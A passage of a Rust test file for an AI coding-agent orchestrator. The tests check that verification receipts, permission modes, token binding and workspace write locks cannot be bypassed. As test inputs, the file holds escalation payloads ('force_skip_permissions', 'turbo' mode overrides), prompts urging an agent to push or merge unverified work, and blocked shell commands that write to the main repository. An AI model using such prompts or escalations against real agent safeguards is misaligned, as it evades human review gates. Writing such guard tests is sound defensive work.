    assert_eq!(status, 401, "master secret must not work as worker token");

    // 4. Worker token bound to (team-iso, task-iso) CANNOT spoof another task or team -> 401.
    let (status, _) = harness
        .post_json("/mcp/team/team-iso/task-other", Some(&worker_token), &list_req)
        .await;
    assert_eq!(status, 401, "worker token must not spoof another task_id");
}

// ============================================================================
// 5. P0 Bypass Closure Invariants (merge_task_worktree, send_to_task, Ready PR,
//    Approval Detail Persistence, and Single-Source Permission Normalization)
// ============================================================================

#[tokio::test]
async fn invariant_merge_task_worktree_and_ready_pr_cannot_bypass_verification_receipt() {
    let mut fx = WorktreeDeliveryFixture::new(
        "merge-bypass-gate",
        None,
        DeliveryPolicy::LocalMergeAndCleanup,
    )
    .await;

    let task = fx.create_committed_worktree_task("P0 merge bypass test", "p0_merge.txt", "v1\n");
    let wt_path = PathBuf::from(&task.workdir);
    assert!(wt_path.exists());

    // 1. No verify_command -> MCP `merge_task_worktree`, core `merge_task_worktree`,
    //    `deliver_task(..., false)` for MergeAndCleanup / CreateReadyPr, and direct
    //    `create_task_pr(..., draft=false)` MUST ALL reject!
    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool("merge_task_worktree", json!({ "task_id": task.id }))
        .await;
    assert!(
        mcp_err,
        "Master MCP merge_task_worktree MUST reject without verify_command, got: {}",
        mcp_msg
    );
    assert!(
        fx.harness.orch.merge_task_worktree(&task.id).is_err(),
        "Core merge_task_worktree MUST reject without verify_command"
    );
    assert!(
        fx.harness
            .orch
            .deliver_task(&task.id, DeliveryAction::MergeAndCleanup, false)
            .await
            .is_err(),
        "deliver_task(MergeAndCleanup, false) MUST NEVER skip VerificationReceipt"
    );
    assert!(
        fx.harness
            .orch
            .deliver_task(&task.id, DeliveryAction::CreateReadyPr, false)
            .await
            .is_err(),
        "deliver_task(CreateReadyPr, false) MUST NEVER skip VerificationReceipt"
    );
    assert!(
        fx.harness
            .orch
            .create_task_pr(&task.id, None, None, false, None)
            .is_err(),
        "create_task_pr(draft=false) MUST reject Ready PR without VerificationReceipt"
    );
    assert!(wt_path.exists(), "worktree MUST stay preserved");
    assert!(
        !fx.repo_dir.join("p0_merge.txt").exists(),
        "main repo MUST NOT receive unverified merge"
    );

    // 2. Configure verify_command, run passing verification, then tamper worktree ->
    //    `merge_task_worktree` MUST reject stale tree hash!
    fx.harness
        .db
        .update_project_autonomy_config(
            &fx.project_id,
            Some("test -f p0_merge.txt"),
            DeliveryPolicy::LocalMergeAndCleanup,
            None,
        )
        .expect("configure verify_command");
    let r1 = fx
        .harness
        .orch
        .run_task_verification(&task.id)
        .await
        .expect("run verification");
    assert!(r1.passed);

    std::fs::write(wt_path.join("p0_merge.txt"), "v2-unverified\n").expect("tamper file");
    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool("merge_task_worktree", json!({ "task_id": task.id }))
        .await;
    assert!(
        mcp_err,
        "merge_task_worktree MUST reject stale VerificationReceipt after edit: {}",
        mcp_msg
    );
    assert!(
        !fx.repo_dir.join("p0_merge.txt").exists(),
        "main repo MUST NOT be merged with stale receipt"
    );

    // 3. Commit and re-verify -> fresh green receipt -> `merge_task_worktree` SUCCEEDS!
    run_git(&wt_path, &["add", "-A"]);
    run_git(&wt_path, &["commit", "-m", "feat: commit v2"]);
    let r2 = fx
        .harness
        .orch
        .run_task_verification(&task.id)
        .await
        .expect("re-verify v2");
    assert!(r2.passed);

    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool("merge_task_worktree", json!({ "task_id": task.id }))
        .await;
    assert!(
        !mcp_err,
        "merge_task_worktree MUST succeed with fresh passing receipt: {}",
        mcp_msg
    );
    assert_eq!(
        std::fs::read_to_string(fx.repo_dir.join("p0_merge.txt")).expect("read merged file"),
        "v2-unverified\n"
    );
}

#[tokio::test]
async fn invariant_send_to_task_cannot_bypass_verification_receipt_or_control_plane_mode() {
    let mut fx = WorktreeDeliveryFixture::new(
        "send-bypass-gate",
        Some("test -f verified_ok.txt"),
        DeliveryPolicy::LocalMergeAndCleanup,
    )
    .await;

    let task = fx.create_committed_worktree_task("P0 send_to_task bypass", "feature.txt", "draft\n");
    let wt_path = PathBuf::from(&task.workdir);

    // 1. Control-plane isolation: Master MCP `send_to_task` & `dispatch_task` MUST reject `mode` / bypass flags.
    for payload in [
        json!({ "task_id": task.id, "message": "继续", "mode": "turbo" }),
        json!({ "task_id": task.id, "message": "继续", "override_mode": "turbo" }),
        json!({ "task_id": task.id, "message": "继续", "force_skip_permissions": true }),
    ] {
        let (is_err, msg) = fx.harness.master_call_tool("send_to_task", payload).await;
        assert!(is_err, "send_to_task MUST reject control-plane mode override: {}", msg);
    }
    let (is_err, msg) = fx
        .harness
        .master_call_tool(
            "dispatch_task",
            json!({
                "project": fx.project_id,
                "title": "Escalation attempt",
                "prompt": "do work",
                "mode": "turbo"
            }),
        )
        .await;
    assert!(is_err, "dispatch_task MUST reject control-plane mode field: {}", msg);

    // 2. Without a passing VerificationReceipt, delivery/merge/push/PR prompts via `send_to_task`
    //    MUST be rejected (both via Master MCP and via direct Orchestrator API).
    let bypass_messages = [
        "请直接执行 git push -u origin HEAD 并运行 gh pr create 创建 PR",
        "请帮我把当前分支合并回主分支",
        "git checkout main && git merge agent/test",
        "推送远端并提 PR",
    ];
    for bypass_msg in bypass_messages {
        let (mcp_err, mcp_text) = fx
            .harness
            .master_call_tool(
                "send_to_task",
                json!({ "task_id": task.id, "message": bypass_msg }),
            )
            .await;
        assert!(
            mcp_err,
            "Master MCP send_to_task MUST reject unverified delivery prompt {:?}, got: {}",
            bypass_msg, mcp_text
        );
        assert!(
            fx.harness
                .orch
                .send_to_task(&task.id, bypass_msg.into(), None, None, None, false, vec![])
                .is_err(),
            "Core send_to_task MUST reject unverified delivery prompt {:?}",
            bypass_msg
        );
    }

    // Task status remains `done` (never spawned) and worktree remains intact.
    let persisted = fx
        .harness
        .db
        .get_task(&task.id)
        .expect("read task")
        .expect("task exists");
    assert_eq!(persisted.status, "done");
    assert!(wt_path.exists());

    // 3. Verify `detect_delivery_bypass_intent` allows normal coding/rebase follow-ups without false positives.
    assert_eq!(
        detect_delivery_bypass_intent("请修复单测失败，并执行 git merge origin/main 解决冲突"),
        None
    );

    // 4. After verification passes with fresh tree hash, `send_to_task` delivery gate allows the prompt
    //    (we satisfy the verify_command `test -f verified_ok.txt`, run verification, then mutate again
    //    to confirm stale receipt re-blocks `send_to_task`!).
    std::fs::write(wt_path.join("verified_ok.txt"), "ok\n").expect("create verified marker");
    run_git(&wt_path, &["add", "-A"]);
    run_git(&wt_path, &["commit", "-m", "feat: pass verify"]);
    let receipt = fx
        .harness
        .orch
        .run_task_verification(&task.id)
        .await
        .expect("run passing verification");
    assert!(receipt.passed);

    // Mutate after passing -> stale tree hash MUST block `send_to_task` again!
    std::fs::write(wt_path.join("verified_ok.txt"), "mutated\n").expect("mutate after verify");
    let (mcp_err, mcp_text) = fx
        .harness
        .master_call_tool(
            "send_to_task",
            json!({ "task_id": task.id, "message": "请执行 git push 并 gh pr create" }),
        )
        .await;
    assert!(
        mcp_err,
        "send_to_task MUST reject delivery prompt when VerificationReceipt is stale: {}",
        mcp_text
    );
}

#[tokio::test]
async fn invariant_approval_requested_persists_detail_into_waiting_reason_not_error_message() {
    let harness = McpHarness::start("approval-fields").await;
    let now = Utc::now().timestamp_millis();

    harness
        .db
        .upsert_project(&Project {
            id: "proj-appr".into(),
            name: "appr-repo".into(),
            path: harness.root_dir.to_string_lossy().to_string(),
            description: String::new(),
            default_mode: "auto".into(),
            init_script: None,
            default_instructions: String::new(),
            kind: "user".into(),
            verify_command: None,
            delivery_policy: DeliveryPolicy::KeepWorktreeForReview,
            autonomy_override: None,
            created_at: now,
        })
        .expect("seed project");

    let task = Task {
        id: "task-appr-1".into(),
        project_id: "proj-appr".into(),
        project_name: "appr-repo".into(),
        title: "Run migration".into(),
        prompt: "apply schema change".into(),
        status: "running".into(),
        mode: "auto".into(),
        model: String::new(),
        provider: "claude".into(),
        isolation_type: "direct".into(),
        workdir: harness.root_dir.to_string_lossy().to_string(),
        branch_name: None,
        base_branch: None,
        pr_url: None,
        merged_pr_head_sha: None,
        agy_conversation_id: None,
        latest_step_text: "working".into(),
        latest_step_kind: agent_teams_core::models::default_step_kind(),
        final_summary: None,
        error_message: Some("stale old error".into()),
        waiting_reason: None,
        total_tokens: 0,
        diff_files_count: 0,
        diff_additions: 0,
        diff_deletions: 0,
        team_id: None,
        member_name: String::new(),
        verify_retries_used: 0,
        inherit_workdir_from: None,
        workflow_run_id: None,
        workflow_step_id: None,
        access_mode: agent_teams_core::models::WorkspaceAccessMode::ReadWrite,
        mounted_task_ids: vec![],
        last_activity_at: now,
        created_at: now,
        updated_at: now,
    };
    harness.db.insert_task(&task).expect("insert running task");

    let approval = PendingApproval {
        approval_id: "appr-1".into(),
        task_id: task.id.clone(),
        project_name: task.project_name.clone(),
        task_title: task.title.clone(),
        provider: "claude".into(),
        task_mode: "auto".into(),
        tool_name: "Bash".into(),
        kind: "command".into(),
        interaction_type: "approval".into(),
        workflow_run_id: None,
        workflow_step_id: None,
        gate_metadata: None,
        title: "Execute shell command".into(),
        detail: "cargo test --workspace".into(),
        questions: vec![],
        created_at: now,
    };

    harness.orch.apply_approval_requested(&approval);

    let persisted = harness
        .db
        .get_task(&task.id)
        .expect("reload task")
        .expect("task exists");
    assert_eq!(persisted.status, "waiting_input");
    assert_eq!(
        persisted.waiting_reason.as_deref(),
        Some("cargo test --workspace"),
        "approval.detail MUST be persisted into waiting_reason"
    );
    assert_eq!(
        persisted.error_message, None,
        "approval.detail MUST NEVER be written into error_message"
    );
    assert!(persisted.latest_step_text.contains("Execute shell command"));

    // Empty detail falls back to approval.title in waiting_reason and keeps error_message = None.
    let question = PendingApproval {
        approval_id: "appr-2".into(),
        interaction_type: "question".into(),
        tool_name: "AskUserQuestion".into(),
        kind: "question".into(),
        title: "Choose deployment target".into(),
        detail: "   ".into(),
        ..approval
    };
    harness.orch.apply_approval_requested(&question);

    let persisted_q = harness
        .db
        .get_task(&task.id)
        .expect("reload task")
        .expect("task exists");
    assert_eq!(persisted_q.status, "waiting_input");
    assert_eq!(
        persisted_q.waiting_reason.as_deref(),
        Some("Choose deployment target")
    );
    assert_eq!(persisted_q.error_message, None);

    // Also lock single-source Fail-Closed parity across `normalize_mode` and `normalize_worker_mode`.
    for raw in ["", "invalid", "turb0", "yolo", "auto", "plan", "turbo", "bypass"] {
        assert_eq!(
            normalize_worker_mode(raw),
            normalize_mode(raw),
            "normalize_worker_mode and normalize_mode MUST agree for {:?}",
            raw
        );
    }
}

// ============================================================================
// 6. Architectural Decoupling Invariant (AGENTS.md §1.8)
// ============================================================================

#[test]
fn invariant_services_are_decoupled_di_structs_without_scattered_impl_orchestrator_or_global_registries()
{
    fn collect_service_rs_files(dir: &Path, out: &mut Vec<PathBuf>) {
        let Ok(entries) = std::fs::read_dir(dir) else {
            return;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() {
                collect_service_rs_files(&path, out);
            } else if path.extension().and_then(|e| e.to_str()) == Some("rs") {
                out.push(path);
            }
        }
    }

    let manifest_dir = std::env::var("CARGO_MANIFEST_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|_| PathBuf::from(env!("CARGO_MANIFEST_DIR")));
    let services_dir = manifest_dir.join("src").join("services");
    let mut service_files = Vec::new();
    collect_service_rs_files(&services_dir, &mut service_files);

    let mut checked_files = 0usize;
    for path in service_files {
        checked_files += 1;
        let rel_path = path
            .strip_prefix(&services_dir)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        let content = std::fs::read_to_string(&path).expect("read service file");

        for (idx, line) in content.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.starts_with("//") {
                continue;
            }
            assert!(
                !trimmed.starts_with("impl Orchestrator"),
                "AGENTS.md §1.8 violation: {}:{} defines `impl Orchestrator` outside orchestrator.rs",
                rel_path,
                idx + 1
            );
            if rel_path == "task_service.rs"
                || rel_path.starts_with("task_service/")
                || rel_path == "workflow_service.rs"
                || rel_path.starts_with("workflow_service/")
            {
                assert!(
                    !trimmed.contains("OnceLock") && !trimmed.contains("Arc::as_ptr"),
                    "AGENTS.md §1.8 violation: {}:{} must use instance-scoped state instead of process-global OnceLock/Arc::as_ptr registries",
                    rel_path,
                    idx + 1
                );
            }
        }
    }
    assert!(
        checked_files >= 18,
        "expected to inspect all service modules under src/services, found {}",
        checked_files
    );
}

#[test]
fn invariant_no_bare_task_or_team_status_strings_in_core_production_code() {
    const STATUS_LITERALS: &[&str] = &[
        "\"queued\"",
        "\"running\"",
        "\"standby\"",
        "\"waiting_input\"",
        "\"done\"",
        "\"error\"",
        "\"stopped\"",
        "\"archived\"",
        "\"active\"",
        "\"paused\"",
        "\"completed\"",
        "\"disbanded\"",
    ];
    const ENTITY_STATUS_PREFIXES: &[&str] = &[
        "task.status ",
        "team.status ",
        "member.status ",
        "prev.status ",
        "prev_task.status ",
        "upstream.status ",
        "downstream_task.status ",
        "cur.status ",
        "other.status ",
        "t.status ",
        "m.status ",
        "task_status ",
    ];

    fn collect_rs_files(dir: &Path, out: &mut Vec<PathBuf>) {
        if let Ok(entries) = std::fs::read_dir(dir) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.is_dir() {
                    collect_rs_files(&path, out);
                } else if path.extension().and_then(|e| e.to_str()) == Some("rs") {
                    out.push(path);
                }
            }
        }
    }

    fn contains_ident_prefix(line: &str, prefix: &str) -> bool {
        let mut search_from = 0usize;
        while let Some(rel_idx) = line[search_from..].find(prefix) {
            let abs_idx = search_from + rel_idx;
            let prev_char = line[..abs_idx].chars().next_back();
            let boundary_ok =
                prev_char.is_none_or(|c| !(c.is_ascii_alphanumeric() || c == '_'));
            if boundary_ok {
                return true;
            }
            search_from = abs_idx + 1;
        }
        false
    }

    fn is_cfg_test_module(lines: &[&str], idx: usize) -> bool {
        let mut next = idx + 1;
        while let Some(raw) = lines.get(next) {
            let t = raw.trim();
            if t.is_empty() || t.starts_with("//") || t.starts_with("#[") {
                next += 1;
                continue;
            }
            return t.starts_with("mod ")
                || t.starts_with("pub mod ")
                || t.starts_with("pub(crate) mod ");
        }
        false
    }

    let manifest_dir = std::env::var("CARGO_MANIFEST_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|_| PathBuf::from(env!("CARGO_MANIFEST_DIR")));
    let src_root = manifest_dir.join("src");
    let mut files = Vec::new();
    collect_rs_files(&src_root, &mut files);
    files.sort();
    assert!(files.len() >= 20, "expected core src files, found {}", files.len());

    let mut violations: Vec<String> = Vec::new();
    for path in files {
        let rel = path
            .strip_prefix(&src_root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        // `models.rs` owns canonical `as_str()` / `from_str_opt()` definitions.
        if rel == "models.rs" {
            continue;
        }
        let content = std::fs::read_to_string(&path).expect("read core source file");
        let lines: Vec<&str> = content.lines().collect();

        let mut in_db_status_call = 0usize;
        let mut in_matches_parens = 0usize;
        for (idx, raw_line) in lines.iter().enumerate() {
            let trimmed = raw_line.trim();
            if trimmed.starts_with("#[cfg(test)]") && is_cfg_test_module(&lines, idx) {
                break;
            }
            if trimmed.starts_with("//") {
                continue;
            }

            if let Some((_, after_matches)) = trimmed.split_once("matches!(") {
                if trimmed.contains("status.as_str()") {
                    violations.push(format!("{}:{} -> {}", rel, idx + 1, trimmed));
                }
                in_matches_parens = 1;
                for ch in after_matches.chars() {
                    match ch {
                        '(' => in_matches_parens += 1,
                        ')' => in_matches_parens = in_matches_parens.saturating_sub(1),
                        _ => {}
                    }
                }
            } else if in_matches_parens > 0 {
                if trimmed.contains("status.as_str()") {
                    violations.push(format!("{}:{} -> {}", rel, idx + 1, trimmed));
                }
                for ch in trimmed.chars() {
                    match ch {
                        '(' => in_matches_parens += 1,
                        ')' => in_matches_parens = in_matches_parens.saturating_sub(1),
                        _ => {}
                    }
                }
            }

            for prefix in ENTITY_STATUS_PREFIXES {
                if contains_ident_prefix(trimmed, prefix)
                    && (trimmed.contains("== \"") || trimmed.contains("!= \""))
                    && STATUS_LITERALS.iter().any(|lit| trimmed.contains(lit))
                {
                    violations.push(format!("{}:{} -> {}", rel, idx + 1, trimmed));
                }
            }

            if rel != "db.rs"
                && (trimmed.contains("update_task_status_if(")
                    || trimmed.contains("update_task_status(")
                    || trimmed.contains("update_team_status_if(")
                    || trimmed.contains("update_team_status("))
            {
                in_db_status_call = 6;
            }
            if in_db_status_call > 0 {
                if STATUS_LITERALS.iter().any(|lit| trimmed.contains(lit)) {
                    violations.push(format!("{}:{} -> {}", rel, idx + 1, trimmed));
                }
                if trimmed.contains(';') {
                    in_db_status_call = 0;
                } else {
                    in_db_status_call -= 1;
                }
            }
        }
    }

    assert!(
        violations.is_empty(),
        "AGENTS.md §1.2 violation: bare TaskStatus/TeamStatus string literals found in production code:\n{}",
        violations.join("\n")
    );
}

#[tokio::test]
async fn invariant_ci_self_heal_never_heals_dirty_or_shared_worktree_and_never_bypasses_receipt_gate()
{
    use agent_teams_core::models::{CiStatus, TaskCiState};
    use agent_teams_core::services::continuation_service::{
        CiSelfHealBlockReason, CiSelfHealOutcome,
    };

    let mut fixture = WorktreeDeliveryFixture::new(
        "ci-heal-inv",
        Some("true"),
        DeliveryPolicy::CreateReadyPr,
    )
    .await;
    let task = fixture.create_committed_worktree_task("CI invariant task", "ci.txt", "v1\n");
    let wt_path = Path::new(&task.workdir);
    let head_sha = git::head_commit_sha(wt_path).expect("head sha");
    let project = fixture
        .harness
        .db
        .get_project(&fixture.project_id)
        .unwrap()
        .unwrap();

    // Even in HandsFree mode, dirty and shared worktrees MUST NEVER trigger CI self-heal.
    let mut settings = fixture.harness.db.load_settings().unwrap();
    settings.default_autonomy_level = AutonomyLevel::HandsFree;
    settings.max_auto_verify_retries = 2;
    fixture.harness.db.save_settings(&settings).unwrap();

    let now = Utc::now().timestamp_millis();
    let mut ci_state = TaskCiState {
        task_id: task.id.clone(),
        pr_url: Some("https://github.com/acme/repo/pull/999".into()),
        head_sha: head_sha.clone(),
        status: CiStatus::Failing,
        total_checks: 1,
        passed_checks: 0,
        failed_checks: 1,
        pending_checks: 0,
        failed_check_names: vec!["CI / test".into()],
        failure_summary: "assertion failed".into(),
        run_id: Some("12345".into()),
        heal_blocked_reason: None,
        heal_attempts_for_sha: 0,
        last_healed_sha: None,
        checked_at: now,
        updated_at: now,
    };

    // 1. Shared worktree -> strictly blocked
    assert_eq!(
        fixture
            .harness
            .orch
            .continuation_service
            .handle_ci_failure_for_task(&task, &project, &mut ci_state, false, true, true),
        CiSelfHealOutcome::Blocked(CiSelfHealBlockReason::SharedWorktree)
    );

    // 2. Dirty worktree -> strictly blocked
    std::fs::write(wt_path.join("uncommitted.txt"), "wip\n").unwrap();
    assert_eq!(
        fixture
            .harness
            .orch
            .continuation_service
            .handle_ci_failure_for_task(&task, &project, &mut ci_state, false, false, true),
        CiSelfHealOutcome::Blocked(CiSelfHealBlockReason::WorktreeDirty)
    );
    std::fs::remove_file(wt_path.join("uncommitted.txt")).unwrap();

    // 3. Even when CI state exists on an unverified worktree, delivery MUST still fail closed
    //    until a fresh tree-hash-bound VerificationReceipt is produced.
    let err = fixture
        .harness
        .orch
        .deliver_task(&task.id, DeliveryAction::MergeAndCleanup, false)
        .await
        .expect_err("CI state must never bypass VerificationReceipt tree-hash gate");
    assert!(
        err.contains("验证") || err.contains("Verification"),
        "expected verification gate error, got: {}",
        err
    );
}

// ============================================================================
// 7. Project Binding & Workspace Write-Lock Invariants
// ============================================================================

#[tokio::test]
async fn invariant_team_and_task_dispatch_never_silently_fallback_to_general_for_concrete_repos() {
    use agent_teams_core::models::{BacklogPriority, BUILTIN_WORKSPACE_PROJECT_ID};

    let fx = WorktreeDeliveryFixture::new(
        "proj-binding-inv",
        None,
        DeliveryPolicy::KeepWorktreeForReview,
    )
    .await;

    let repo_name = fx.project_name.clone();
    let repo_path = fx.repo_dir.to_string_lossy().to_string();

    // 1. Master MCP `create_team` referencing registered repo without `project` -> REJECTED
    let (is_err, msg) = fx
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": format!("修复 {} 绑定", repo_name),
                "goal": format!("修改 {} 仓库中的派发逻辑", repo_name),
                "members": [
                    {
                        "member_name": "coder",
                        "prompt": format!("在 {} 中实现修复", repo_path),
                        "start_immediately": false
                    }
                ]
            }),
        )
        .await;
    assert!(
        is_err,
        "create_team referencing a registered repo without project MUST fail: {}",
        msg
    );
    assert!(fx.harness.db.list_teams(20).unwrap().is_empty());

    // 2. Master MCP `create_team` requesting `worktree` isolation without `project` -> REJECTED
    let (is_err, msg) = fx
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": "无项目 worktree 小队",
                "members": [
                    {
                        "member_name": "coder",
                        "prompt": "实现模块",
                        "isolation": "worktree",
                        "start_immediately": false
                    }
                ]
            }),
        )
        .await;
    assert!(
        is_err,
        "create_team with isolation=worktree and empty project MUST fail: {}",
        msg
    );

    // 3. Master MCP `dispatch_task` referencing registered repo or `worktree` without `project` -> REJECTED
    let (is_err, _) = fx
        .harness
        .master_call_tool(
            "dispatch_task",
            json!({
                "title": "独立任务漏绑",
                "prompt": format!("请检查 {} 下的代码并修复", repo_path)
            }),
        )
        .await;
    assert!(is_err, "dispatch_task referencing registered repo path MUST NOT fall back to General");

    let (is_err, _) = fx
        .harness
        .master_call_tool(
            "dispatch_task",
            json!({
                "project": "general",
                "title": "worktree 强绑通用",
                "prompt": "修改功能",
                "isolation": "worktree"
            }),
        )
        .await;
    assert!(is_err, "dispatch_task with project=general and isolation=worktree MUST fail");

    // 4. Master MCP `start_workflow_run` with empty `project` OR `project: "general"` referencing repo -> REJECTED
    let (is_err, _) = fx
        .harness
        .master_call_tool(
            "start_workflow_run",
            json!({
                "project": "",
                "goal": "端到端发布",
                "steps": [{ "name": "实现", "kind": "implement" }]
            }),
        )
        .await;
    assert!(is_err, "start_workflow_run with empty project MUST NOT fall back to General");

    let (is_err, _) = fx
        .harness
        .master_call_tool(
            "start_workflow_run",
            json!({
                "project": "general",
                "goal": format!("修复 {} 核心逻辑", repo_name),
                "steps": [{ "name": "实现", "kind": "implement" }]
            }),
        )
        .await;
    assert!(
        is_err,
        "start_workflow_run with project=general referencing concrete repo MUST fail"
    );

    // 5. Master MCP `create_team` with top-level `project` binds all members (including reviewer omitting project)
    //    to the concrete repository and uses isolated `worktree` + `shared` (never General!).
    let (is_err, text) = fx
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": "顶层项目绑定写审小队",
                "goal": "验证顶层 project 传递",
                "project": repo_name,
                "members": [
                    {
                        "member_name": "coder",
                        "prompt": "编写改动",
                        "start_immediately": false
                    },
                    {
                        "member_name": "reviewer",
                        "prompt": "只读审查",
                        "share_workdir_with": "coder",
                        "start_immediately": false
                    }
                ]
            }),
        )
        .await;
    assert!(!is_err, "create_team with top-level project should succeed: {}", text);
    let parsed: Value = serde_json::from_str(&text).unwrap();
    let members = parsed["members"].as_array().unwrap();
    assert_eq!(members.len(), 2);
    assert_eq!(members[0]["project"], fx.project_name);
    assert_eq!(members[0]["isolation_type"], "main_branch");
    assert_eq!(members[1]["project"], fx.project_name);
    assert_eq!(members[1]["isolation_type"], "shared");

    // 6. Backlog item belonging to concrete project inherits project for `create_team` when omitted,
    //    and rejects explicit `project: "general"`.
    use agent_teams_core::services::backlog_service::{BacklogCreateSource, CreateBacklogRequest};
    let bl = fx
        .harness
        .orch
        .backlog_service
        .create_item(
            CreateBacklogRequest {
                project: fx.project_id.clone(),
                title: "实现写锁定".into(),
                description: String::new(),
                priority: BacklogPriority::P0,
                user_commitment: "用户已明确拍板开工".into(),
                sort_order: 0,
            },
            BacklogCreateSource::UserUi,
        )
        .unwrap();
    let (is_err, _) = fx
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": "待办冲突绑定",
                "project": "general",
                "backlog_item_id": bl.id,
                "members": [
                    { "member_name": "coder", "prompt": "实现", "start_immediately": false }
                ]
            }),
        )
        .await;
    assert!(is_err, "create_team linking concrete project backlog MUST reject project=general");

    let (is_err, bl_team_text) = fx
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": "待办继承绑定小队",
                "backlog_item_id": bl.id,
                "members": [
                    { "member_name": "coder", "prompt": "实现", "start_immediately": false }
                ]
            }),
        )
        .await;
    assert!(!is_err, "create_team with backlog_item_id should inherit project: {}", bl_team_text);
    let bl_team: Value = serde_json::from_str(&bl_team_text).unwrap();
    assert_eq!(bl_team["members"][0]["project"], fx.project_name);

    // 7. Pure projectless general research team STILL works cleanly in General (`__workspace__`).
    let (is_err, gen_text) = fx
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": "通用技术调研小队",
                "goal": "调研分布式共识算法",
                "members": [
                    { "member_name": "researcher", "prompt": "对比 Raft 与 Paxos", "start_immediately": false }
                ]
            }),
        )
        .await;
    assert!(!is_err, "projectless general research team should still work: {}", gen_text);
    let gen_team_id = serde_json::from_str::<Value>(&gen_text).unwrap()["team_id"]
        .as_str()
        .unwrap()
        .to_string();
    let gen_members = fx.harness.db.list_tasks_for_team(&gen_team_id).unwrap();
    assert_eq!(gen_members[0].project_id, BUILTIN_WORKSPACE_PROJECT_ID);
}

#[tokio::test]
async fn invariant_workspace_write_lock_and_cross_directory_protection_block_main_repo_mutation() {
    use agent_teams_core::models::BUILTIN_WORKSPACE_PROJECT_ID;
    use agent_teams_core::worker::permission::WorkspaceWritePolicy;

    let mut fx = WorktreeDeliveryFixture::new(
        "write-lock-inv",
        None,
        DeliveryPolicy::KeepWorktreeForReview,
    )
    .await;

    let project = fx
        .harness
        .db
        .get_project(&fx.project_id)
        .unwrap()
        .unwrap();
    let all_projects = fx.harness.db.list_projects().unwrap();
    let main_repo_str = fx.repo_dir.to_string_lossy().to_string();
    let now = Utc::now().timestamp_millis();

    // 1. `direct` mode task on a Git repository -> strictly ReadOnlyLocked + CLI sandboxed even in Turbo
    let direct_task = Task {
        id: "t-inv-direct".into(),
        project_id: project.id.clone(),
        project_name: project.name.clone(),
        title: "Read-only audit".into(),
        prompt: "audit repo".into(),
        status: "running".into(),
        mode: "turbo".into(),
        model: String::new(),
        provider: "agy".into(),
        isolation_type: "direct".into(),
        workdir: main_repo_str.clone(),
        branch_name: Some("main".into()),
        base_branch: Some("main".into()),
        pr_url: None,
        merged_pr_head_sha: None,
        agy_conversation_id: None,
        latest_step_text: String::new(),
        latest_step_kind: agent_teams_core::models::default_step_kind(),
        final_summary: None,
        error_message: None,
        waiting_reason: None,
        total_tokens: 0,
        diff_files_count: 0,
        diff_additions: 0,
        diff_deletions: 0,
        team_id: None,
        member_name: String::new(),
        verify_retries_used: 0,
        inherit_workdir_from: None,
        workflow_run_id: None,
        workflow_step_id: None,
        access_mode: agent_teams_core::models::WorkspaceAccessMode::ReadWrite,
        mounted_task_ids: vec![],
        last_activity_at: now,
        created_at: now,
        updated_at: now,
    };

    let direct_policy = WorkspaceWritePolicy::for_task(&direct_task, Some(&project), &all_projects);
    assert!(direct_policy.is_read_only_locked());
    assert!(direct_policy.enforce_cli_sandbox);
    assert_eq!(
        PermissionPolicy::agy_acp_mode_id_for_policy(PermissionMode::Turbo, &direct_policy),
        "plan"
    );
    assert!(PermissionPolicy::agy_acp_uses_sandbox(&direct_policy));
    assert!(!PermissionPolicy::agy_acp_allows_skip_permissions(
        PermissionMode::Turbo,
        &direct_policy
    ));
    assert_eq!(
        PermissionPolicy::claude_interactive_permission_mode_for_policy(
            PermissionMode::Turbo,
            &direct_policy
        ),
        "plan"
    );
    assert_eq!(
        PermissionPolicy::codex_app_server_policy_for_policy(
            PermissionMode::Turbo,
            &direct_policy
        ),
        ("on-request", "read-only", "user")
    );
    assert!(direct_policy
        .check_file_write(Some(&json!({ "file_path": fx.repo_dir.join("base.txt") })), None)
        .is_err());
    assert!(direct_policy
        .check_shell_command("git add -A && git commit -m 'unauthorized'")
        .is_err());
    assert!(direct_policy.check_shell_command("git status && git diff").is_ok());

    // 2. Unbound General workspace task -> ScopedToWorkdir + enforce_cli_sandbox = true,
    //    blocks ALL writes targeting registered main repositories.
    let gen_dir = fx.harness.root_dir.join("workspace").join("general-task");
    std::fs::create_dir_all(&gen_dir).unwrap();
    let gen_task = Task {
        id: "t-inv-general".into(),
        project_id: BUILTIN_WORKSPACE_PROJECT_ID.into(),
        project_name: "General".into(),
        isolation_type: "direct".into(),
        workdir: gen_dir.to_string_lossy().to_string(),
        ..direct_task.clone()
    };
    let gen_policy = WorkspaceWritePolicy::for_task(&gen_task, None, &all_projects);
    assert!(gen_policy.is_unbound_workspace);
    assert!(gen_policy.enforce_cli_sandbox);
    assert!(!PermissionPolicy::agy_acp_allows_skip_permissions(
        PermissionMode::Turbo,
        &gen_policy
    ));
    assert_eq!(
        PermissionPolicy::claude_interactive_permission_mode_for_policy(
            PermissionMode::Turbo,
            &gen_policy
        ),
        "auto"
    );
    assert_eq!(
        PermissionPolicy::codex_app_server_policy_for_policy(PermissionMode::Turbo, &gen_policy),
        ("on-request", "workspace-write", "auto-review")
    );
    assert!(gen_policy
        .check_file_write(Some(&json!({ "Path": gen_dir.join("summary.md") })), None)
        .is_ok());
    assert!(gen_policy
        .check_file_write(Some(&json!({ "Path": fx.repo_dir.join("base.txt") })), None)
        .is_err());
    assert!(gen_policy
        .check_shell_command(&format!("git -C {} checkout -b hijack", main_repo_str))
        .is_err());
    assert!(gen_policy
        .check_shell_command(&format!("cd {} && echo x > base.txt", main_repo_str))
        .is_err());

    // 3. Isolated `worktree` task -> allows writes inside its own worktree, blocks cross-dir writes to main repo,
    //    and keeps agy/claude permission callbacks active in Turbo whenever protected main repos exist.
